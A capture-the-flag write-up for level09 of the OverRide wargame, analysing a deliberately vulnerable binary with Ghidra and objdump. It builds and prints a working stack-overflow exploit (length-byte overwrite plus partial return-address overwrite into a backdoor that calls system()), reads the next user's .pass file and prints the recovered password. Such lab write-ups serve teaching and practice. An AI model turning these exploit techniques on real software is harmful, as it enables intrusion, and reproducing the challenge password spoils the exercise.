# Program behavior

The program sequentially asks for two different inputs: first a username and then a message. After each input, a corresponding response is printed.

```bash
level09@OverRide:~$ ./level09 
--------------------------------------------
|   ~Welcome to l33t-m$n ~    v1337        |
--------------------------------------------
>: Enter your username
>>: UserInput_1
>: Welcome, UserInput_1
>: Msg @Unix-Dude
>>: UserInput_2
>: Msg sent!
```

# Static analysis 

## Ghidra

After decompiling the binary with Ghidra, we can identify several functions besides main(). One particularly interesting function is secret_backdoor(), which is never called during the regular program execution.

**main()**
```C
undefined8 main(void)

{
  puts(
      "--------------------------------------------\n|   ~Welcome to l33t-m$n ~    v1337        |\n--------------------------------------------"
      );
  handle_msg();
  return 0;
}
```
The main() function simply prints the welcome banner and calls handle_msg(), which handles the username and message input.

**handle_msg()**
```C
void handle_msg(void)

{
  undefined1 local_c8 [140];
  undefined8 local_3c;
  undefined8 local_34;
  undefined8 local_2c;
  undefined8 local_24;
  undefined8 local_1c;
  undefined4 local_14;
  
  local_3c = 0;
  local_34 = 0;
  local_2c = 0;
  local_24 = 0;
  local_1c = 0;
  local_14 = 0x8c;
  set_username(local_c8);
  set_msg(local_c8);
  puts(">: Msg sent!");
  return;
}
```
The function allocates a 140-byte buffer (local_c8) and initializes several additional local variables.

One particularly interesting variable is local_14, which is initialized to 0x8c (140 decimal).

Both set_username() and set_msg() receive the address of local_c8 as their argument.

**set_username()**
```C
void set_username(long param_1)

{
  long lVar1;
  char *pcVar2;
  char local_98 [140];
  int local_c;
  
  pcVar2 = local_98;
  for (lVar1 = 0x10; lVar1 != 0; lVar1 = lVar1 + -1) {
    pcVar2[0] = '\0';
    pcVar2[1] = '\0';
    pcVar2[2] = '\0';
    pcVar2[3] = '\0';
    pcVar2[4] = '\0';
    pcVar2[5] = '\0';
    pcVar2[6] = '\0';
    pcVar2[7] = '\0';
    pcVar2 = pcVar2 + 8;
  }
  puts(">: Enter your username");
  printf(">>: ");
  fgets(local_98,0x80,_stdin);
  for (local_c = 0; (local_c < 0x29 && (local_98[local_c] != '\0')); local_c = local_c + 1) {
    *(char *)(param_1 + 0x8c + (long)local_c) = local_98[local_c];
  }
  printf(">: Welcome, %s",(char *)(param_1 + 0x8c));
  return;
}
```
The function reads up to 127 characters into local_98 using fgets().

The subsequent loop copies up to 0x29 (41) bytes from the input buffer to the address param_1 + 0x8c.

Since param_1 points to local_c8 in handle_msg(), the destination starts 140 bytes after the beginning of that buffer.

This is particularly interesting because the destination extends beyond the declared 140-byte buffer and overlaps with other local variables in the stack frame.

As we will see later, this allows us to manipulate the length value initialized in handle_msg().

**set_msg()**
```C
void set_msg(char *param_1)

{
  long lVar1;
  char *pcVar2;
  char local_408 [1024];
  
  pcVar2 = local_408;
  for (lVar1 = 0x80; lVar1 != 0; lVar1 = lVar1 + -1) {
    pcVar2[0] = '\0';
    pcVar2[1] = '\0';
    pcVar2[2] = '\0';
    pcVar2[3] = '\0';
    pcVar2[4] = '\0';
    pcVar2[5] = '\0';
    pcVar2[6] = '\0';
    pcVar2[7] = '\0';
    pcVar2 = pcVar2 + 8;
  }
  puts(">: Msg @Unix-Dude");
  printf(">>: ");
  fgets(local_408,0x400,_stdin);
  strncpy(param_1,local_408,(long)*(int *)(param_1 + 0xb4));
  return;
}
```

The message is read into a 1024-byte local buffer using fgets().

The interesting part is the subsequent call to `strncpy()`:

```C
strncpy(param_1, local_408, (long)*(int *)(param_1 + 0xb4));
```

Instead of using a fixed, validated length, the function reads an integer from param_1 + 0xb4 and uses it as the number of bytes to copy.

Since param_1 points to local_c8, this corresponds to an offset of 180 bytes from the beginning of the buffer.

This is the same area that can be modified through the username input.

Consequently, we can influence the number of bytes copied into local_c8, potentially causing a stack buffer overflow.

**secret_backdoor()**
```C
void secret_backdoor(void)

{
  char local_88 [128];
  
  fgets(local_88,0x80,_stdin);
  system(local_88);
  return;
}
```
This function reads up to 127 characters from standard input and passes the resulting string directly to system().

This allows arbitrary shell command execution with the privileges of the running process.

Since the function is never called during normal execution, it is likely intended as the target of a control-flow hijack.


## objdump

A closer look at the disassembly confirms the relevant stack layout and the location of secret_backdoor().

The function starts at offset 0x88c:

```bash
000000000000088c <secret_backdoor>:
  88c: 55                    push   %rbp
  88d: 48 89 e5              mov    %rsp,%rbp
  890: 48 83 c4 80           add    $0xffffffffffffff80,%rsp
  ...
  8ad: e8 be fe ff ff        callq  770 <fgets@plt>
  ...
  8b9: e8 82 fe ff ff        callq  740 <system@plt>
  8be: c9                    leaveq
  8bf: c3                    retq
```

The disassembly of handle_msg() also confirms the initial length value:

```bash
8ff: c7 45 f4 8c 00 00 00   movl $0x8c,-0xc(%rbp)
```

The buffer starts at rbp - 0xc0, while the length variable is located at rbp - 0xc.

Therefore, the offset between the buffer and the length variable is:

```bash
0xc0 - 0x0c = 0xb4 = 180 bytes
```

The saved RBP is located 192 bytes after the beginning of the buffer, followed by the saved return address at offset 200.

# Vulnerability identification

The vulnerability results from combining the out-of-bounds write in set_username() with the attacker-controlled copy length in set_msg().

The initial length is set to 0x8c (140 bytes). However, set_username() allows us to overwrite the first byte of this value.

By providing 40 bytes of padding followed by 0xca, we change the length from:

```bash
8c 00 00 00
```

to

```bash
ca 00 00 00
```

This changes the copy length to 0xca (202 bytes).

As a result, set_msg() executes:

```bash
strncpy(param_1, local_408, 202);
```

Although the destination buffer is only 140 bytes long, 202 bytes are copied into it.

This allows us to overwrite the saved RBP and the saved return address of handle_msg().

# Exploit development

## Desing Payload

The exploit consists of two separate inputs.

### First input – manipulate the copy length

```bash
input1 = "\xff" * 40 + "\xca"
```

The first 40 bytes fill the area between the beginning of the username field and the length variable.

The final byte overwrites the least significant byte of the original length value (0x8c), changing it to 0xca (202 bytes).

### Second input – overwrite the return address

```bash
input2 = "\xff" * 200 + target
```

The first 200 bytes overwrite the buffer and the saved RBP.

The remaining bytes are intended to overwrite the saved return address with the address of secret_backdoor().

Since the binary has PIE enabled, the actual runtime address of secret_backdoor() is randomized. However, we can take advantage of a partial overwrite.

The function is located at offset 0x88c within the binary. With a typical page-aligned PIE base address, the lower two bytes of its runtime address are 0x488c.

Therefore, we only need to overwrite the lower two bytes of the original return address, leaving the remaining bytes unchanged.

The target is encoded in little-endian format:

```bash
target = struct.pack("<I", 0x488c)
```

Since strncpy() copies exactly 202 bytes, only the first two bytes (8c 48) of this value are actually copied.

# Final exploit

```bash
(python -c 'import struct, sys, time; \
target = struct.pack("<I", 0x488c); \
input1 = "\xff"*40 + "\xca"; \
input2 = "\xff"*200 + target; \
sys.stdout.write(input1 + "\n"); \
sys.stdout.flush(); \
time.sleep(0.5); \
sys.stdout.write(input2 + "\n"); \
sys.stdout.flush()'; cat) | ./level09
```

The two inputs are sent sequentially, with a short delay between them to allow the program to process the username before receiving the message.

The final cat keeps standard input open and allows us to interact with the shell spawned by system().

# Exploitation result

After the overflow, handle_msg() reaches its epilogue:

```bash
leaveq
retq
```

The ret instruction uses the partially overwritten return address and redirects execution to secret_backdoor().

The backdoor then executes our shell command.

We successfully obtain a shell as user end and can retrieve the password file via `cat /home/user/end/.pass` now.

```
j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
```